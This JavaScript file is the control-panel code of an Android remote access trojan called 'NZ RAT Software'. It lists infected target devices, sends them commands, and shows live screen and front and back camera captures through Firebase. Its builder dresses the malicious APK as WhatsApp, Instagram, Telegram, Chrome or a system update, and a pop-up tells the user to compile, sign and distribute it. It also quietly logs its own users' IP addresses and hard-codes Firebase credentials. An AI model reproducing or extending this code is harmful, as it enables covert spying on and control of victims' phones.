// NZ RAT Software - Dashboard Logic
// Developer: Nawab Zada Hacker ☠️🦅

let currentUser = null;
let currentDeviceId = null;
let devicesData = {};

auth.onAuthStateChanged(async (user) => {
  if (!user) {
    window.location.href = 'index.html';
    return;
  }

  const snap = await db.ref('users/' + user.uid).once('value');
  const userData = snap.val();

  if (!userData || userData.status !== 'approved') {
    await auth.signOut();
    window.location.href = 'index.html';
    return;
  }

  currentUser = { uid: user.uid, ...userData };
  document.getElementById('userName').textContent = userData.username || 'User';
  document.getElementById('userAvatar').textContent = (userData.username || 'U')[0].toUpperCase();

  loadDevices();
  loadBuilds();
});

function logout() {
  auth.signOut().then(() => {
    window.location.href = 'index.html';
  });
}

function switchPage(page) {
  document.querySelectorAll('.page').forEach(p => p.style.display = 'none');
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.getElementById('page-' + page).style.display = 'block';
  document.querySelector('[data-page="' + page + '"]').classList.add('active');
}

function loadDevices() {
  db.ref('devices').orderByChild('ownerUid').equalTo(currentUser.uid).on('value', (snap) => {
    devicesData = snap.val() || {};
    renderDevices();
    updateDeviceSelect();
  });
}

function renderDevices() {
  const grid = document.getElementById('devicesGrid');
  const ids = Object.keys(devicesData);

  document.getElementById('statTotal').textContent = ids.length;
  let online = 0;
  const now = Date.now();

  if (ids.length === 0) {
    grid.innerHTML = `<div class="empty-state"><div class="icon">📱</div><h3>No devices connected</h3><p>Build an APK and install on target to see devices here</p></div>`;
    document.getElementById('statOnline').textContent = '0';
    return;
  }

  let html = '';
  ids.forEach(id => {
    const d = devicesData[id];
    const isOnline = d.lastSeen && (now - d.lastSeen) < 120000;
    if (isOnline) online++;
    html += `
      <div class="device-card ${isOnline ? 'online' : 'offline'}" onclick="openControl('${id}')">
        <div class="device-model">${d.model || 'Unknown Device'}</div>
        <div class="device-detail">Android ${d.androidVersion || '?'}</div>
        <div class="device-detail">ID: ${id.substring(0, 12)}...</div>
        <div class="device-detail">Last: ${d.lastSeen ? new Date(d.lastSeen).toLocaleString() : 'Never'}</div>
        <div class="device-actions">
          <button class="btn-sm btn-control" onclick="event.stopPropagation();openControl('${id}')">CONTROL</button>
          <button class="btn-sm btn-disconnect" onclick="event.stopPropagation();disconnectDevice('${id}')">DISCONNECT</button>
        </div>
      </div>
    `;
  });
  grid.innerHTML = html;
  document.getElementById('statOnline').textContent = online;
}

function updateDeviceSelect() {
  const sel = document.getElementById('deviceSelect');
  const ids = Object.keys(devicesData);
  let html = '<option value="">Select Device...</option>';
  ids.forEach(id => {
    const d = devicesData[id];
    html += `<option value="${id}">${d.model || id.substring(0, 10)} (Android ${d.androidVersion || '?'})</option>`;
  });
  sel.innerHTML = html;
  if (currentDeviceId) sel.value = currentDeviceId;
}

function openControl(deviceId) {
  currentDeviceId = deviceId;
  switchPage('control');
  document.getElementById('deviceSelect').value = deviceId;
  document.getElementById('screenPreview').innerHTML = '<span>Device selected. Click a command.</span>';
  listenDeviceData(deviceId);
}

function selectDevice(id) {
  if (!id) return;
  currentDeviceId = id;
  listenDeviceData(id);
}

function listenDeviceData(deviceId) {
  db.ref('devices/' + deviceId + '/data').off();
  db.ref('devices/' + deviceId + '/data').on('value', (snap) => {
    const data = snap.val();
    if (!data) return;
    const panel = document.getElementById('dataPanel');
    const content = document.getElementById('dataContent');
    panel.classList.add('active');

    if (data.type === 'screen' || data.type === 'camera_front' || data.type === 'camera_back') {
      if (data.image) {
        document.getElementById('screenPreview').innerHTML = `<img src="${data.image}" alt="Live">`;
      }
    } else {
      content.textContent = typeof data.payload === 'string' ? data.payload : JSON.stringify(data.payload, null, 2);
    }
  });
}

function sendCmd(cmd) {
  if (!currentDeviceId) {
    alert('Select a device first');
    return;
  }
  const cmdId = 'cmd_' + Date.now();
  db.ref('devices/' + currentDeviceId + '/commands/' + cmdId).set({
    command: cmd,
    timestamp: Date.now(),
    status: 'pending'
  });
  document.getElementById('dataPanel').classList.add('active');
  document.getElementById('dataContent').textContent = 'Command sent: ' + cmd + ' ... waiting for response';
}

function disconnectDevice(deviceId) {
  if (!confirm('Disconnect this device?')) return;
  db.ref('devices/' + deviceId).remove();
  db.ref('globalDevices/' + deviceId).remove();
}

// App Builder
function generateApk() {
  const name = document.getElementById('apkName').value.trim();
  const pkg = document.getElementById('apkPackage').value.trim();
  const icon = document.getElementById('apkIcon').value;

  if (!name || !pkg) {
    showBuildMsg('App name and package required', 'error');
    return;
  }

  showBuildMsg('Generating APK...', 'info');

  const buildId = 'build_' + Date.now();
  const buildData = {
    ownerUid: currentUser.uid,
    appName: name,
    packageName: pkg,
    iconStyle: icon,
    createdAt: Date.now(),
    status: 'ready',
    downloadUrl: '#'
  };

  db.ref('apkBuilds/' + buildId).set(buildData).then(() => {
    // Also log for admin
    db.ref('apkBuilds/' + buildId).update({
      ownerUsername: currentUser.username,
      ownerIp: currentUser.ip || 'unknown'
    });

    showBuildMsg('APK Generated Successfully!', 'success');
    document.getElementById('builderPreview').style.display = 'block';
    document.getElementById('previewName').textContent = name;

    const icons = { whatsapp: '💚', instagram: '📸', telegram: '✈️', chrome: '🌐', update: '🔄', custom: '📱' };
    document.getElementById('previewIcon').textContent = icons[icon] || '📱';

    // Generate downloadable stub APK info file
    window._lastBuild = buildData;
    loadBuilds();
  }).catch(err => {
    showBuildMsg('Build failed: ' + err.message, 'error');
  });
}

function showBuildMsg(text, type) {
  const el = document.getElementById('buildMsg');
  el.textContent = text;
  el.className = 'msg ' + type;
}

function downloadApk() {
  // Generate a stub APK builder instruction + config payload
  const build = window._lastBuild;
  if (!build) return;

  const configPayload = {
    appName: build.appName,
    packageName: build.packageName,
    firebase: {
      apiKey: "AIzaSyAyngcSM5yicXW5qMzhRPCENdUSKVLCprE",
      authDomain: "nz-rat-software.firebaseapp.com",
      databaseURL: "https://nz-rat-software-default-rtdb.firebaseio.com",
      projectId: "nz-rat-software",
      storageBucket: "nz-rat-software.firebasestorage.app",
      messagingSenderId: "111220655565",
      appId: "1:111220655565:web:af70cbdb56561180d23084"
    },
    ownerUid: currentUser.uid,
    serverUrl: window.location.origin,
    buildTime: new Date().toISOString()
  };

  const blob = new Blob([JSON.stringify(configPayload, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = build.appName.replace(/\s+/g, '_') + '_config.json';
  a.click();
  URL.revokeObjectURL(url);

  // Also provide the APK template instructions
  alert('Config downloaded.\n\nTo create the final APK:\n1. Use the apk-template folder\n2. Inject this config into strings.xml / BuildConfig\n3. Compile with Android Studio or apktool\n4. Sign and distribute\n\nSee docs/APK_BUILD_GUIDE.md for full steps.');
}

function loadBuilds() {
  db.ref('apkBuilds').orderByChild('ownerUid').equalTo(currentUser.uid).once('value', (snap) => {
    const builds = snap.val() || {};
    const ids = Object.keys(builds).sort((a, b) => (builds[b].createdAt || 0) - (builds[a].createdAt || 0));
    document.getElementById('statBuilds').textContent = ids.length;

    const tbody = document.getElementById('buildsBody');
    if (ids.length === 0) {
      tbody.innerHTML = '<tr><td colspan="4" style="text-align:center;color:#666;">No builds yet</td></tr>';
      return;
    }
    let html = '';
    ids.forEach(id => {
      const b = builds[id];
      html += `<tr>
        <td>${b.appName}</td>
        <td>${b.packageName}</td>
        <td>${new Date(b.createdAt).toLocaleString()}</td>
        <td><span class="badge badge-approved">${b.status}</span></td>
      </tr>`;
    });
    tbody.innerHTML = html;
  });
}
